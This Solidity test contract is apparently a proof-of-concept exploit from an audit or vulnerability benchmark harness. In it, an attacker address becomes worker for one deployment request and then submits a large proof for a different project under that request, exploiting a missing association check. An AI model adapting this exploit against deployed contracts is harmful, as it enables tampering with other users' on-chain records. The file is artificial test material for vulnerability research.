// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_23_L09_r1 is ExhibitHarness {
    function _createProjectAndRequest(
        address user,
        bytes32 pid,
        string memory proposal,
        string memory serverURL
    ) internal returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, serverURL);
    }

    function _largeProof(uint256 len) internal pure returns (string memory) {
        bytes memory b = new bytes(len);
        for (uint256 i = 0; i < len; i++) {
            b[i] = "A";
        }
        return string(b);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        address victim = address(0xBEEF);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");

        bytes32 reqA = _createProjectAndRequest(victim, pidA, "proposalA", "urlA");
        _createProjectAndRequest(victim, pidB, "proposalB", "urlB");

        // Attacker becomes the authorized worker for request A.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidA, reqA);

        // Max-length proof regime: very large proof string.
        string memory proof = _largeProof(10000);

        // Attack: submit proof for project B using request A (mismatched association).
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pidB, reqA, proof);

        // Harmful outcome: proof is stored under request A despite project B being supplied.
        assertEq(blueprint.getDeploymentProof(reqA), proof, "proof not stored under mismatched project");
    }
}
